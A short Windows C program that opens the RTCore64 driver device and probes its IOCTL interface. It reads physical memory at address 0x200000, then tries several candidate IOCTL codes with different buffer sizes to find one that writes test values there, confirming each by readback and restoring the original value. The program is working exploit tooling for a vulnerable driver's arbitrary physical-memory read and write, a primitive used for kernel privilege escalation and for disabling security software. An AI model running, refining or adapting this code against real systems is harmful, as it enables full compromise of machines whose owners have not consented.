#include <windows.h>
#include <stdio.h>
#include <stdint.h>
#pragma comment(lib, "advapi32.lib")

int main() {
    HANDLE h = CreateFileA("\\\\.\\RTCore64", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 1;

    /* Read original value at a safe physical address (high enough to not be BIOS) */
    uint32_t rbuf[2] = { 0x200000, 0 };  /* 2MB mark */
    DWORD ret = 0;
    DeviceIoControl(h, 0x8000200C, rbuf, 8, rbuf, 8, &ret, NULL);
    uint32_t original = rbuf[1];
    printf("Original value at phys 0x200000: 0x%08X\n", original);

    /* Try write IOCTLs with 12-byte buffer: [addr32][value32][pad] */
    uint32_t write_ioctls[] = { 0x80002010, 0x80002014, 0x80002018, 0x8000201C, 0x80002020 };
    for (int i = 0; i < 5; i++) {
        uint32_t wbuf[3] = { 0x200000, 0x41414141, 0 };
        DWORD wr = 0;
        BOOL ok = DeviceIoControl(h, write_ioctls[i], wbuf, 12, wbuf, 12, &wr, NULL);
        if (!ok) continue;

        /* Readback */
        uint32_t vbuf[2] = { 0x200000, 0 };
        DeviceIoControl(h, 0x8000200C, vbuf, 8, vbuf, 8, &ret, NULL);
        printf("After IOCTL 0x%08X (12b): readback=0x%08X %s\n", 
               write_ioctls[i], vbuf[1], vbuf[1] == 0x41414141 ? "WRITE WORKS!" : "");

        if (vbuf[1] == 0x41414141) {
            /* Restore */
            uint32_t rbk[3] = { 0x200000, original, 0 };
            DeviceIoControl(h, write_ioctls[i], rbk, 12, rbk, 12, &wr, NULL);
            printf("Restored original value\n");
            break;
        }
    }

    /* Also try 8-byte write buffer: [addr32][value32] */
    for (int i = 0; i < 5; i++) {
        uint32_t wbuf[2] = { 0x200000, 0x42424242 };
        DWORD wr = 0;
        BOOL ok = DeviceIoControl(h, write_ioctls[i], wbuf, 8, wbuf, 8, &wr, NULL);
        if (!ok) continue;

        uint32_t vbuf[2] = { 0x200000, 0 };
        DeviceIoControl(h, 0x8000200C, vbuf, 8, vbuf, 8, &ret, NULL);
        printf("After IOCTL 0x%08X (8b): readback=0x%08X %s\n",
               write_ioctls[i], vbuf[1], vbuf[1] == 0x42424242 ? "WRITE WORKS!" : "");
        if (vbuf[1] == 0x42424242) {
            uint32_t rbk[2] = { 0x200000, original };
            DeviceIoControl(h, write_ioctls[i], rbk, 8, rbk, 8, &wr, NULL);
            printf("Restored original value\n");
            break;
        }
    }

    CloseHandle(h);
    return 0;
}
